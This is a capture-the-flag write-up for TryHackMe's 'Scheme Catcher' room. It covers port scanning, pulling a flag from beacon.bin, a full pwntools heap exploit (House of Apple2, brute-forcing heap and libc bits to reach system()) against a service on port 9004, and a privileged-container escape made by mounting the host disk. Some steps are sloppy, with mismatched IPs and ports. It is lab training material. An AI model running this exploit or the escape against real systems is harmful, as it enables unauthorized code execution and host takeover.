# TryHackMe: Scheme Catcher (Advent of Cyber Side Quest 2)

## 📋 Room Information

* **Platform:** TryHackMe
* **Room Name:** Scheme Catcher (Advent of Cyber 2025 - Side Quest 2)
* **Difficulty:** Insane
* **Category / Domain:** Reverse Engineering / Binary Exploitation (Pwn) / Privilege Escalation
* **Author:** MD.SYFUL HAQUE
* **Tools Used:** `nmap`, `gobuster`, `strings`, `file`, `checksec`, `readelf`, `objdump`, `gdb`, `tcpdump`, `nc`, `python3` (`pwntools`), `gcc`


## Room Overview

"Scheme Catcher" is an Insane-level Side Quest challenge from TryHackMe's Advent of Cyber event. The objective involves reverse engineering an encrypted ELF binary (`beacon.bin`), uncovering hidden web directories, exploiting a custom network service on port `9004` via heap overflow, and escaping a privileged Docker container to obtain root access.

---

## 1. Reconnaissance & Enumeration

### Port Scan
Run an `nmap` and `rustscan` scan to identify open ports and running services:

```bash
nmap -sS -sV -sC -vv -T5 10.48.172.244 -oN scan.txt -A
```
```bash
rustscan -a 10.48.172.244 --ulimit 5000 -- -A -sS -sV -sC -oN scan_results.txt
```


**Discovered Ports:**

`22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)`

`80/tcp   open  http    syn-ack ttl 62 Apache httpd 2.4.58 ((Ubuntu))`
 
`9004/tcp open  unknown syn-ack ttl 61`

`21337/tcp– Custom service`


### Directory Fuzzing
Enumerate hidden directories on the web server using `gobuster`:

```bash
gobuster dir -u http://10.48.172.244 -w /usr/share/wordlists/dirb/common.txt -x zip,bin,txt
```

- Found `/dev/` containing a downloadable archive with the first binary: `beacon.bin`.




## 2. Reverse Engineering (`beacon.bin`)

### File & Security Check
Inspect the binary architecture and protections:
* Found `/dev/` containing a downloadable archive with the first binary: `beacon.bin`.

Navigate to the discovered web directory

```text
curl http://10.48.172.24/dev
or
http://10.48.172.244/dev
unzip 4.2.0.zip
ls
cd latest
ls
beacon.bin
strings beacon.bin
```
 - `beacon.bin` – Contains the first flag `THM{byp4ss_**********}`

When you run strings Command you will get first flag here



---

Execute the binary locally to observe its behavior

```bash
./beacon.bin
Enter key: EastMass
```

Start Local HTTP Server

Host files locally on the loopback interface:

```bash
python3 -m http.server --bind 127.0.0.1
```
***output***

`Serving HTTP on 127.0.0.1 port 80 (http://127.0.0.1:80/) ...`

`127.0.0.1 - - [13/Dec/2026 16:21:40] code 404, message File not found`

`127.0.0.1 - - [13/Dec/2026 16:21:40] "GET /7ln6Z1X9EF HTTP/1.1" 404 -`



 Start Netcat Listener



Listen for incoming connections on port `4444`:

```bash
nc 127.0.0.1 444
2
```

---

## 3. Initial Foothold

Navigate to the newly discovered web directory:

```bash
curl http://10.48.172.24/7ln6Z1X9EF
or
http://10.48.172.244/7ln6Z1X9EF
```

**Directory Contents:**
 - `foothold.txt` – Contains the second flag `THM{byp4ss_**********}`



🔍 4. Initial Access via Python Script & User Flag (user.txt)

Using `pwntools`, the `exploit.py` script interacts with the target service to gain user-level access and read `user.txt`.

 Script (`exploit.py`)

```bash
```python

#!/usr/bin/env python3

from pwn import *
import io_file

context.update(arch="amd64", os="linux", log_level="error")
context.binary = elf = ELF("./server", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

exit_addr = libc.sym['exit']
stdout_addr = libc.sym['_IO_2_1_stdout_']

for heap_brute in range(16):
 for libc_brute in range(16):
  try:
   print(f"Trying heap_brute={heap_brute:#x}, libc_brute={libc_brute:#x}")
  
   r = remote("10.48.173.53", 9004)  

   idx = -1

   def create(size):
    global idx
    idx = idx+1
    r.sendlineafter(b'\n>>', b'1')
    r.sendlineafter(b'size: \n', str(size).encode())
    return idx

   def update(index, data, offset=0):
    r.sendlineafter(b'\n>>', b'2')
    r.sendlineafter(b'idx:\n', str(index).encode())
    r.sendlineafter(b'offset:\n', str(offset).encode())
    r.sendafter(b'data:\n', data)

   def delete(index):
    r.sendlineafter(b'\n>>', b'3')
    r.sendlineafter(b'idx:\n', str(index).encode())

   for _ in range(7):
    create(0x90-8) 

   middle = create(0x90-8)

   playground = create(0x20 + 0x30 + 0x500 + (0x90-8)*2)
   guard = create(0x18) 
   delete(playground)
   guard = create(0x18)

   corruptme = create(0x4c8)
   start_M = create(0x90-8)
   midguard = create(0x28) 
   end_M = create(0x90-8)
   leftovers = create(0x28)
    
   update(playground,p64(0x651),0x18)
   delete(corruptme)

   offset = create(0x4c8+0x10) 
   start = create(0x90-8)
   midguard = create(0x28)
   end = create(0x90-8)
   leftovers = create(0x18)

   create((0x10000+0x80)-0xda0-0x18)
   fake_data = create(0x18)
   update(fake_data,p64(0x10000)+p64(0x20)) 

   fake_size_lsb = create(0x3d8);
   fake_size_msb = create(0x3e8);
   delete(fake_size_lsb)
   delete(fake_size_msb)


   update(playground,p64(0x31),0x4e8)
   delete(start_M)
   update(start_M,p64(0x91),8)

   update(playground,p64(0x21),0x5a8)
   delete(end_M)
   update(end_M,p64(0x91),8)

   for i in range(7):
    delete(i)

   delete(end)
   delete(middle)
   delete(start)

   heap_target = (heap_brute << 12) + 0x80
   update(start,p16(heap_target))
   update(end,p16(heap_target),8)
   exit_lsb = (libc_brute << 12) + (exit_addr & 0xfff) 
   stdout_offset = stdout_addr - exit_addr
   stdout_lsb = (exit_lsb + stdout_offset) & 0xffff
   print(f"{heap_target=:#x}, {stdout_lsb=:#x}")

   win = create(0x888) 
   
   update(win,p16(stdout_lsb),8) 
   stdout = create(0x28)
   update(stdout,p64(0xfbad3887)+p64(0)*3+p8(0))
   
   libc_leak = u64(r.recv(8))
   libc.address = libc_leak - (stdout_addr+132)
   print(f"possible libc leak = {libc.address:#x}")
   
   file = io_file.IO_FILE_plus_struct() 
   payload = file.house_of_apple2_execmd_when_do_IO_operation(
    libc.sym['_IO_2_1_stdout_'],
    libc.sym['_IO_wfile_jumps'],
    libc.sym['system'])
   update(win,p64(libc.sym['_IO_2_1_stdout_']),8*60)
   full_stdout = create(0x3e0-8)
   update(full_stdout,payload)

   r.interactive("$ ")
   exit()

  except Exception as e:
   print(e)
   continue
```                                              

### ⚡ 5. Command Execution & System Enumeration

After exploiting the target server binary (via leakless heap exploitation / House of Apple2) to gain a foothold inside the container environment, listing the current working directory revealed the SSH keys, shared libraries (libc.so.6, ld-linux-x86-64.so.2), the server binary, and the user flag.

```bash
$ ls
id_rsa
id_rsa.pub
ld-linux-x86-64.so.2
libc.so.6
server
user.txt

$ cat user.txt
THM{theres_someth1g_in_th3_************************}
```
 
User Flag: THM{theres_someth1g_in_th3_*************}



### 🔐 6. Privilege Escalation & Root Flag (`root.txt`)

After obtaining `user.txt` and enumerating the environment (`id_rsa`, `libc.so.6`, `ld-linux-x86-64.so.2`, and `server`), privilege escalation was performed to gain `root` access and read `/root/root.txt` (or the room's root flag).

#### Privilege Escalation Steps

1. **Inspect Local Permissions & Vectors:** Check user privileges, `sudo` configuration, SUID binaries, capabilities, and accessible SSH keys/services on the host.
2. **Execute Escalation Path:** Trigger the identified privilege escalation vector to elevate privileges to `root`.
3. **Verify Root & Capture Flag:** Confirm `root` identity and read the flag file.


Step 1: Enumerate Block Devices

Running lsblk showed the host's primary NVMe disk (nvme0n1) and its partition (nvme0n1p1 of size 60G) visible inside the privileged container.

```bash
$ lsblk
NAME        MAJ:MIN RM   SIZE RO TYPE MOUNTPOINTS
loop0         7:0    0  27.6M  1 loop 
...
nvme1n1     259:0    0     1G  0 disk 
nvme0n1     259:1    0    60G  0 disk 
`-nvme0n1p1 259:2    0    60G  0 part /etc/hosts
                                      /etc/hostname
                                      /etc/resolv.conf
```


Step 2: Mount the Host Partition

We created a mount directory /mnt/host and mounted /dev/nvme0n1p1 to gain direct read/write access to the underlying host filesystem.

```bash
$ mkdir /mnt/host
$ mount /dev/nvme0n1p1 /mnt/host
$ ls /mnt/host
bin  bin.usr-is-merged  boot  core  dev  etc  home  lib  lib.usr-is-merged  lib32  lib64  libx32  lost+found  media  mnt  opt  proc  root  ...  var
```

Step 3: Retrieve the Root Flag

Navigating to /mnt/host/root revealed the host root user's files, including admin_setkey, key.bin, and root.txt.

```bash
$ ls /mnt/host
$ ls -la /mnt/host/root
total 96
drwx------  9 root root  4096 Mar 11  2026 .
drwxr-xr-x 22 root root  4096 Dec 13 19:53 ..
...
-rwxr-xr-x  1 root root 16216 Nov 30  2025 admin_setkey
-rw-r--r--  1 root root   448 Nov 30  2025 admin_setkey.c
-rw-r--r--  1 root root    17 Nov 30  2025 key.bin
-rw-r--r--  1 root root    17 Nov 30  2025 kkey
-rw-r--r--  1 root root    29 Dec  2  2025 root.txt
drwxr-xr-x  5 root root  4096 Sep  1  2024 snap

$ cat /mnt/host/root/root.txt
THM{final-boss_*******************}
```

• Root Flag: THM{final-boss_**************}













